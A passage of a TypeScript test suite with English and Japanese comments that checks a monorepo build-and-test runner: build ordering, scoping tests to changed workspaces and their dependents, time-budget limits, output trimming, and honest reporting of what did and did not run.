          exitCode: 1,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(rep.toolchain).toBe('unsupported');
    expect(rep.note).toContain('yarn.lock');
    expect(rep.install).toBeNull();
    // Never ran a build that could only fail misleadingly.
    // 誤解を招く失敗しかしないビルドは決して実行していない。
    expect(calls).toEqual([]);
    expect(rep.note).not.toContain('Critical');
  });

  it('reorders when two affected packages have an undeclared source-reach', () => {
    // Both the needer (`aaa`) and the undeclared-needed (`zzz`) are changed, and the
    // alphabet orders the needer first. The TS2307 names an in-set package; filtering
    // on `!built.has` (not `!set.includes`) lets that trigger a reorder via alsoBuild
    // rather than terminal-fail with a false "Correlate → Critical".
    //
    // 日本語
    // 必要とする側（`aaa`）と、宣言されずに必要とされる側（`zzz`）の両方が変更されており、アルファベット順では
    // 必要とする側が先になる。TS2307 は集合内のパッケージを名指しする。（`!set.includes` ではなく）`!built.has` で
    // フィルタすることで、それが alsoBuild による並べ替えを引き起こし、偽の「Correlate → Critical」で
    // 終端失敗にならない。
    // 【補足】exec は zzz がビルドされる前の aaa のビルドだけ TS2307 で失敗させ、並べ替えで解決することを確かめる。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/aaa', {
      name: '@x/aaa',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/zzz', {
      name: '@x/zzz',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/aaa/src/x.ts', 'packages/zzz/src/y.ts']);

    let zzzBuilt = false;
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        const ws = /--workspace="([^"]+)"/.exec(command)?.[1] ?? '';
        if (command.startsWith('npm run build') && ws === 'packages/zzz') {
          zzzBuilt = true;
        }
        if (
          command.startsWith('npm run build') &&
          ws === 'packages/aaa' &&
          !zzzBuilt
        ) {
          return {
            command,
            exitCode: 2,
            seconds: 1,
            timedOut: false,
            output: "error TS2307: Cannot find module '@x/zzz'",
          };
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    // The reorder fixed it — a green build, not a terminal false failure.
    // 並べ替えで解決した — 終端の偽の失敗ではなく、緑のビルド。
    expect(rep.ok).toBe(true);
    expect(rep.buildSet.indexOf('packages/zzz')).toBeLessThan(
      rep.buildSet.indexOf('packages/aaa'),
    );
  });

  // The exec seam stands in for real `npm run`: these tests are about which packages
  // get built, in what order, and how a result is classified — not about npm's own
  // workspace resolution. Driving real npm here made the suite spawn dozens of slow
  // subprocesses under parallelism and hang; the seam is deterministic and instant.
  //
  // 日本語
  // exec の差し替え口（seam）が実際の `npm run` の代わりをする: これらのテストは、どのパッケージが
  // どの順でビルドされ、結果がどう分類されるかについてのもので、npm 自身のワークスペース解決についてではない。
  // ここで実際の npm を動かすと、並列実行下でスイートが遅いサブプロセスを何十個も起動してハングした。
  // 差し替え口なら決定的で一瞬で終わる。
  // 【補足】wsOf はコマンド文字列から `--workspace="..."` の値を取り出し、okExec は常に成功を返す exec。
  // `NonNullable<Parameters<typeof runBuildTest>[0]['exec']>` は runBuildTest の第 1 引数の exec
  // プロパティの型から undefined を除いたもの（関数型を型レベルで抽出する TypeScript の書き方）。
  const wsOf = (command: string): string =>
    /--workspace="([^"]+)"/.exec(command)?.[1] ?? '';
  const okExec: NonNullable<Parameters<typeof runBuildTest>[0]['exec']> = (
    command,
  ) => ({ command, exitCode: 0, seconds: 1, timedOut: false, output: '' });

  it('rescues the runner summary from a trimmed middle', () => {
    // A failing suite's tail is all failure details and npm epilogue, which
    // pushes the one-line `Tests  3 failed | 1132 passed` summary into the
    // omitted middle — measured live on PR #8176, where the count check then
    // found no summary anywhere in the kept report. Tested against trimOutput
    // directly: the injected exec seam used elsewhere bypasses the trim, which
    // is exactly how the gap shipped.
    //
    // 日本語
    // 失敗したスイートの末尾は失敗の詳細と npm の締めくくり出力ばかりで、1 行の
    // `Tests  3 failed | 1132 passed` という要約が省略される中間部に押し出される — PR #8176 で実測され、
    // そのとき件数チェックは残されたレポートのどこにも要約を見つけられなかった。trimOutput を直接テストする:
    // 他で使われる注入 exec の差し替え口は切り詰めを経由しないので、まさにそうしてこの抜けが出荷された。
    const summary = 'Tests  3 failed | 1132 passed (1135)';
    const trimmed = trimOutput(
      'head\n' + 'x'.repeat(3000) + `\n${summary}\n` + 'y'.repeat(9000),
    );
    expect(trimmed).toContain(summary);
    expect(trimmed).toContain('runner summaries kept');
    // The colored form a real pipe delivers is rescued too.
    // 実際のパイプが渡す色付き（ANSI エスケープ付き）の形も救出される。
    const colored = `Tests\x1b[2m  \x1b[22m\x1b[31m3 failed\x1b[39m | 1132 passed`;
    expect(
      trimOutput(
        'h\n' + 'x'.repeat(3000) + `\n${colored}\n` + 'y'.repeat(9000),
      ),
    ).toContain(colored);
  });

  it('caps the rescue so hostile prose cannot void the trim', () => {
    // 40k lines matching the summary shape made the trim a no-op (1.6MB in,
    // 1.6MB out) — the rescue saves a handful of lines, never the middle.
    //
    // 日本語
    // 要約の形にマッチする 4 万行のせいで切り詰めが無効化されていた（1.6MB 入って 1.6MB 出る）—
    // 救出するのはほんの数行であり、中間部全体ではない。
    const hostile =
      'head\n' +
      Array.from({ length: 5000 }, (_, i) => `Test ${i} passed thing`).join(
        '\n',
      ) +
      '\n' +
      'y'.repeat(9000);
    const trimmed = trimOutput(hostile);
    expect(trimmed.length).toBeLessThan(hostile.length / 4);
  });

  it('buildOnly builds the same set but runs NO tests', () => {
    // For the merge-base tree an A/B probe compares against: base's suite was
    // green before this PR existed, so running it measures nothing about the
    // diff and doubles the cost of the one thing the probe does need — a
    // compiled tree to run against.
    //
    // 日本語
    // A/B プローブが比較するマージベースのツリー用: ベース側のスイートはこの PR が存在する前に緑だったので、
    // それを実行しても差分について何も測れず、プローブが本当に必要とする唯一のもの — 実行対象となる
    // コンパイル済みのツリー — のコストを倍にするだけだ。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);

    const args = {
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    };
    const withTests = runBuildTest(args);
    const buildOnly = runBuildTest({ ...args, buildOnly: true });

    expect(withTests.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
    ]);
    expect(withTests.testScope).toBeDefined();
    expect(buildOnly.test).toEqual([]);
    // The probe runs no tests, so it must not claim a scoping decision — a
    // testScope on it would read as "the suite ran" in the agent's brief.
    //
    // 日本語
    // プローブはテストを実行しないので、スコープの決定を主張してはならない — testScope があると、
    // エージェントの brief では「スイートが実行された」と読まれてしまう。
    expect(buildOnly.testScope).toBeUndefined();
    // The build itself is untouched — same set, same commands, same verdict.
    // ビルド自体は変わらない — 同じ集合、同じコマンド、同じ判定。
    expect(buildOnly.buildSet).toEqual(withTests.buildSet);
    expect(buildOnly.build.map((b) => b.command)).toEqual(
      withTests.build.map((b) => b.command),
    );
    expect(buildOnly.ok).toBe(true);
    // And the note must not claim tests it did not run.
    // そして注記は実行していないテストを主張してはならない。
    expect(buildOnly.note).toContain('build-only');
    expect(buildOnly.note).not.toContain('ran the tests');
    // The WRITE half of the probe stamp, on the main results-initializer
    // path: a probe report without it read as a completed zero-suite run on
    // --resume — the probe/completed misclassification the split exists to
    // prevent. The non-probe sibling must not carry it.
    //
    // 日本語
    // プローブのスタンプの「書き込み」側、主な結果初期化経路でのもの: これが無いプローブのレポートは
    // --resume 時に「スイート 0 個の完了した実行」と読まれていた — この分割が防ぐために存在する、
    // プローブ/完了の誤分類である。プローブでない兄弟側はこれを持ってはならない。
    expect(buildOnly.buildOnly).toBe(true);
    expect(withTests.buildOnly).toBeUndefined();
  });

  // 【補足】変更ワークスペースとその依存元（dependents）にビルドとテストの両方を絞ること。
  it('scopes build AND tests to the changed workspace and its dependents', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/leaf', {
      name: '@x/leaf',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    // Enough unrelated islands that the two-package closure stays under the
    // more-than-half cap and the scoped path is what this test exercises.
    //
    // 日本語
    // 無関係な「島」パッケージを十分に置き、2 パッケージのクロージャ（closure）が「半分超」の上限を下回るようにし、
    // このテストが範囲付きの経路を通るようにする。
    for (const island of ['island1', 'island2', 'island3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { build: 'exit 0', test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.affected).toEqual(['packages/core']);
    // core changed, so leaf's compile is where a break would surface.
    // core が変更されたので、壊れるとすれば leaf のコンパイルで表面化する。
    expect(rep.buildSet).toContain('packages/leaf');
    // The islands depend on nothing that changed.
    // 島パッケージは変更されたものに何も依存していない。
    expect(rep.buildSet).not.toContain('packages/island1');
    // The changed workspace's tests run — and so do its dependent's: a
    // behaviour change in core can fail leaf's suite while leaf still compiles.
    //
    // 日本語
    // 変更ワークスペースのテストが実行され — その依存元のテストも実行される: core の振る舞いの変更は、
    // leaf がコンパイルできても leaf のスイートを失敗させ得る。
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test --workspace="packages/leaf"',
    ]);
    expect(rep.testScope).toEqual({
      workspaces: ['packages/core', 'packages/leaf'],
    });
    // The note names the scope, so the review body can state what ran.
    // 注記がスコープを名指しするので、レビュー本文は何が実行されたかを述べられる。
    expect(rep.note).toContain('packages/core, packages/leaf');
    expect(rep.note).not.toContain('Caveat:');
    expect(rep.ok).toBe(true);
  });

  it('tests the TRANSITIVE dependents of a changed workspace, not just direct ones', () => {
    // core <- mid <- top: a behaviour change in core can surface in top's suite
    // with mid unchanged in between. The closure must follow the chain.
    //
    // 日本語
    // core <- mid <- top: core の振る舞いの変更は、間の mid が変わらなくても top のスイートで表面化し得る。
    // クロージャは連鎖をたどらなければならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/mid', {
      name: '@x/mid',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/top', {
      name: '@x/top',
      // devDependencies count: a test-only consumer is still a consumer.
      // devDependencies も数える: テスト専用の利用者もやはり利用者である。
      devDependencies: { '@x/mid': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3', 'i4']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope).toEqual({
      workspaces: ['packages/core', 'packages/mid', 'packages/top'],
    });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test --workspace="packages/mid"',
      'npm test --workspace="packages/top"',
    ]);
    expect(rep.ok).toBe(true);
  });

  it('builds what a MIDDLE package compiles against, but tests only the closure', () => {
    // core <- mid <- top plus islands; changing mid means the BUILD set is
    // {core, mid, top} (mid compiles against core) while the TEST scope is
    // the closure {mid, top} — core's suite cannot have been broken by a
    // change to its consumer, and the note must not claim it ran.
    //
    // 日本語
    // core <- mid <- top と島: mid を変更するとビルド集合は {core, mid, top}（mid は core に対してコンパイルする）、
    // 一方テストスコープはクロージャ {mid, top} — core のスイートがその利用者の変更で壊れることはあり得ず、
    // 注記は core が実行されたと主張してはならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/mid', {
      name: '@x/mid',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/top', {
      name: '@x/top',
      dependencies: { '@x/mid': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3', 'i4']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/mid/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.buildSet).toContain('packages/core');
    expect(rep.buildSet).toContain('packages/mid');
    expect(rep.testScope).toEqual({
      workspaces: ['packages/mid', 'packages/top'],
    });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/mid"',
      'npm test --workspace="packages/top"',
    ]);
    expect(rep.note).toContain('tests scoped to packages/mid, packages/top');
    expect(rep.ok).toBe(true);
  });

  it('excludes a build-only dependent from the test scope and the note', () => {
    // leaf depends on core but defines no test script: nothing runs for it,
    // so naming it would claim coverage that cannot exist.
    //
    // 日本語
    // leaf は core に依存するがテストスクリプトを定義していない: 何も実行されないので、
    // それを名指しすると存在し得ないカバレッジを主張することになる。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/leaf', {
      name: '@x/leaf',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    // The build set still has leaf — its compile is where a break surfaces.
    // ビルド集合にはやはり leaf が含まれる — 壊れるとすればそのコンパイルで表面化する。
    expect(rep.buildSet).toContain('packages/leaf');
    expect(rep.testScope).toEqual({ workspaces: ['packages/core'] });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
    ]);
    // The note names what ran and must not claim the build-only dependent was
    // tested — naming it would assert a coverage that cannot exist.
    //
    // 日本語
    // 注記は実行したものを名指しし、ビルドのみの依存元がテストされたと主張してはならない —
    // 名指しすれば存在し得ないカバレッジを断言することになる。
    expect(rep.note).toContain('packages/core');
    expect(rep.note).toContain('defines a test script');
    expect(rep.note).not.toContain('packages/leaf');
  });

  // 【補足】ルートの package.json がワークスペースに依存していれば、ルートのスイート（'.'）も依存元として実行されること。
  it('runs the root suite as a dependent when the root package.json declares a workspace dependency', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
        dependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3', 'i4']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.workspaces).toContain('.');
    // Affected first: the changed workspace's own suite is unstarvable.
    // 影響を受けたもの（affected）が先: 変更ワークスペース自身のスイートは予算不足で飢えさせられない。
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test',
    ]);
    expect(rep.ok).toBe(true);
  });

  it('keeps a build-only root out of the test scope and the half-cap count', () => {
    // The root declares a dependency on the changed member but defines NO test
    // script: it joins the closure only as '.', the script filter drops it, and
    // — because it is not a testable suite — it must not inflate the half-cap
    // denominator either. The script filter and the rootRuns gate are what
    // guarantee both; this pins the resulting scope.
    //
    // 日本語
    // ルートは変更メンバーへの依存を宣言するがテストスクリプトを定義していない: クロージャには '.' としてだけ加わり、
    // スクリプトフィルタがそれを落とし — テスト可能なスイートではないので — 半分上限（half-cap）の分母も
    // 水増ししてはならない。両方を保証するのはスクリプトフィルタと rootRuns ゲートであり、このテストは
    // その結果のスコープを固定する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { build: 'exit 0' },
        dependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/a', {
      name: '@x/a',
      dependencies: { '@x/core': '*' },
      scripts: { test: 'exit 0' },
    });
    pkg('packages/island', { name: '@x/island', scripts: { test: 'exit 0' } });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    // 2 of the 3 testable workspaces is past half, so the caveat fires — the
    // build-only root is NOT counted as a fourth testable suite.
    //
    // 日本語
    // テスト可能な 3 ワークスペースのうち 2 つは半分を超えるので注意書きが発動する —
    // ビルドのみのルートは 4 つ目のテスト可能スイートとして数えられない。
    expect(rep.testScope?.workspaces).toEqual(['packages/a', 'packages/core']);
    expect(rep.testScope?.caveat).toContain('2 of 3 testable workspaces');
    // Affected (core) runs first; dependents follow.
    // 影響を受けた core が先に実行され、依存元が続く。
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test --workspace="packages/a"',
    ]);
  });

  it('builds a workspace whose only edge is a dependency on the root package', () => {
    // docs depends on the root's NAME and the root depends on core, so docs is
    // in the test closure through the root. The build set is computed over the
    // same root-inclusive graph, so docs is built before it is tested — a
    // suite must never run against artifacts that were never compiled.
    //
    // 日本語
    // docs はルートの「名前」に依存し、ルートは core に依存するので、docs はルート経由でテストクロージャに入る。
    // ビルド集合も同じルート込みのグラフで計算されるので、docs はテストされる前にビルドされる —
    // コンパイルされていない成果物に対してスイートを実行してはならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { build: 'exit 0', test: 'exit 0' },
        dependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/docs', {
      name: '@x/docs',
      dependencies: { r: '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.workspaces).toContain('packages/docs');
    // docs is built (the drift R2-23 fixed) — and so is the root: docs names
    // the root as a dependency, so the root joins the graph and its own
    // `build` runs like any other package's, dependencies-first.
    //
    // 日本語
    // docs はビルドされる（R2-23 が修正したずれ）— ルートもそう: docs がルートを依存として名指しするので、
    // ルートがグラフに加わり、そのルート自身の `build` も他のパッケージと同様に依存先から順に実行される。
    expect(rep.buildSet).toContain('packages/docs');
    expect(rep.buildSet).toContain('packages/core');
    expect(rep.buildSet).toContain('.');
    expect(rep.build.map((b) => b.command)).toEqual([
      'npm run build --workspace="packages/core"',
      'npm run build',
      'npm run build --workspace="packages/docs"',
    ]);
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test',
      'npm test --workspace="packages/docs"',
    ]);
    expect(rep.ok).toBe(true);
  });

  it('buildOnly measures the SAME set as the full run in the root-bridge case', () => {
    // The merge-base probe is the baseline an A/B verdict is computed against:
    // if its build set excluded the root bridge (and docs behind it), base
    // would run docs's suite against artifacts the full run compiles —
    // manufacturing a behavioural difference out of thin air.
    //
    // 日本語
    // マージベースのプローブは A/B 判定の基準線である: そのビルド集合がルートの橋渡し（とその先の docs）を
    // 除外していたら、ベース側はフル実行がコンパイルする成果物に対して docs のスイートを実行することになり —
    // 何も無いところから振る舞いの差をでっち上げてしまう。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { build: 'exit 0', test: 'exit 0' },
        dependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/docs', {
      name: '@x/docs',
      dependencies: { r: '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);

    const args = {
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    };
    const withTests = runBuildTest(args);
    const buildOnly = runBuildTest({ ...args, buildOnly: true });

    expect(withTests.buildSet).toContain('.');
    expect(buildOnly.buildSet).toEqual(withTests.buildSet);
    expect(buildOnly.build.map((b) => b.command)).toEqual(
      withTests.build.map((b) => b.command),
    );
    expect(buildOnly.test).toEqual([]);
    expect(buildOnly.ok).toBe(true);
  });

  it('skips a fan-out root suite — the scoped member suites are the coverage', () => {
    // The root's `test` fans out over every workspace: running it as bare
    // `npm test` would repeat the ENTIRE suite inside one command deadline,
    // the fallback this command refuses. It must not appear among the test
    // commands, and the caveat must say why.
    //
    // 日本語
    // ルートの `test` は全ワークスペースに展開（fan out）する: 素の `npm test` として実行すると、スイート
    // 「全体」を 1 コマンドの期限内で繰り返すことになり、このコマンドが拒否するフォールバックそのものになる。
    // テストコマンドに現れてはならず、注意書きがその理由を述べなければならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: {
          build: 'exit 0',
          test: 'npm run test --workspaces --if-present',
        },
        dependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/docs', {
      name: '@x/docs',
      dependencies: { r: '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3', 'i4']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test --workspace="packages/docs"',
    ]);
    expect(rep.testScope?.workspaces).not.toContain('.');
    expect(rep.testScope?.caveat).toContain('fans out');
    expect(rep.note).toContain('fans out');
    expect(rep.ok).toBe(true);
  });

  it('attempts every suite with the REMAINING budget and names only the never-attempted', () => {
    // Suites of ~2s of real wall clock against a 16s budget: core runs — with
    // a deadline shrunk to what remains, never the full 60s — and the suites
    // the floor cuts off are named notRun. Reserving a full per-command
    // deadline per suite (the old guard) would have run NONE of them.
    //
    // 日本語
    // 実時間 約 2 秒のスイートを 16 秒の予算で実行する: core は実行される — 期限は全 60 秒ではなく残りの
    // 時間に縮められる — そして下限（floor）で切られたスイートは notRun として名指しされる。スイートごとに
    // コマンド期限まるごとを確保する方式（旧ガード）では、1 つも実行されなかったはずだ。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/a', {
      name: '@x/a',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/b', {
      name: '@x/b',
      dependencies: { '@x/a': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const testCalls: Array<{ command: string; timeoutMs: number }> = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      budget: 16,
      install: false,
      exec: (command, _cwd, timeoutMs) => {
        if (command.startsWith('npm test')) {
          testCalls.push({ command, timeoutMs });
          // Real wall clock, so the budget actually drains.
          // 実時間を消費させるので、予算が実際に減る。
          // 【補足】Atomics.wait は SharedArrayBuffer 上で同期的にスレッドを止める（同期 sleep の定番手段）。
          Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 2000);
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    // core (affected) ran with a deadline shrunk to the remaining budget; a
    // and b fell below the 15s attempt floor and are named, not faked.
    //
    // 日本語
    // core（影響あり）は残り予算まで縮めた期限で実行された。a と b は 15 秒の試行下限を下回ったので、
    // 偽のタイムアウトにせず名指しされる。
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
    ]);
    expect(testCalls.every((c) => c.timeoutMs < 60_000)).toBe(true);
    // Structural: workspaces names what ran (scope order), notRun what was
    // never attempted.
    //
    // 日本語
    // 構造上: workspaces は実行したもの（スコープ順）を、notRun は一度も試行されなかったものを名指しする。
    expect(rep.testScope?.workspaces).toEqual(['packages/core']);
    expect(rep.testScope?.notRun).toEqual(['packages/a', 'packages/b']);
    expect(rep.note).toContain('not run: packages/a, packages/b');
    expect(rep.ok).toBe(true);
  });

  it('routes builds and suites to notBuilt/notRun below the attempt floor — never a fake timeout', () => {
    // Budget below the 15s floor from the start: no build is attempted (an
    // attempt would manufacture a fake timeout), no suite runs against
    // artifacts never compiled, and the report says both plainly.
    //
    // 日本語
    // 予算が最初から 15 秒の下限を下回っている: ビルドは試行しない（試行すれば偽のタイムアウトをでっち上げる）、
    // コンパイルされていない成果物に対してスイートは実行しない、そしてレポートは両方をはっきり述べる。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/leaf', {
      name: '@x/leaf',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      budget: 1,
      install: false,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(calls.filter((c) => c.startsWith('npm run build'))).toEqual([]);
    expect(rep.test).toEqual([]);
    // Nothing reports as built or run that was not.
    // ビルドも実行もされていないものが、されたと報告されることは無い。
    expect(rep.buildSet).toEqual([]);
    expect(rep.testScope?.workspaces).toEqual([]);
    expect(rep.testScope?.notRun).toEqual(['packages/core', 'packages/leaf']);
    expect(rep.note).toContain('not built: packages/core, packages/leaf');
    expect(rep.note).toContain('before any suite could run');
    expect(rep.ok).toBe(true);
  });

  it('names budget-stopped UNTESTABLE suites in notRun too', () => {
    // The budget-break push must be UNFILTERED: a suite the build phase
    // left unbuilt (untestable) and the budget then never attempted
    // otherwise stayed in testScope.workspaces — reported as run and
    // passed though zero test commands executed.
    //
    // 日本語
    // 予算切れ時の push はフィルタ無しでなければならない: ビルドフェーズがビルドしないまま残した（テスト不能な）
    // スイートで、その後予算により一度も試行されなかったものは、以前は testScope.workspaces に残り続けていた —
    // テストコマンドが 1 つも実行されていないのに、実行されて成功したと報告されていた。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/d', {
      name: '@x/d',
      dependencies: { '@x/a': '*', '@x/x': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/x', {
      name: '@x/x',
      scripts: { build: 'exit 0' },
    });
    writePlan(['packages/a/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      budget: 16,
      install: false,
      exec: (command) => {
        if (command.startsWith('npm run build')) {
          // Real wall clock, so the budget actually drains.
          // 実時間を消費させるので、予算が実際に減る。
          Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 2000);
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    // `a` builds (2s), then the floor stops the build phase with x and d
    // unbuilt, and the test phase starts below the floor.
    //
    // 日本語
    // `a` がビルドされ（2 秒）、その後下限がビルドフェーズを止めて x と d は未ビルドのまま、
    // テストフェーズは下限を下回った状態で始まる。
    expect(rep.test).toEqual([]);
    expect(rep.testScope?.workspaces).toEqual([]);
    expect(rep.testScope?.notRun).toEqual(['packages/a', 'packages/d']);
    expect(rep.note).toContain('not run: packages/a, packages/d');
    expect(rep.ok).toBe(true);
  });

  it('discloses a budget-stopped single-root suite instead of claiming no test script', () => {
    // The workspace branch names the budget when every suite was trimmed;
    // a single-root repo carries no testScope, and its note used to claim
    // the package defines no test script — though the script is exactly
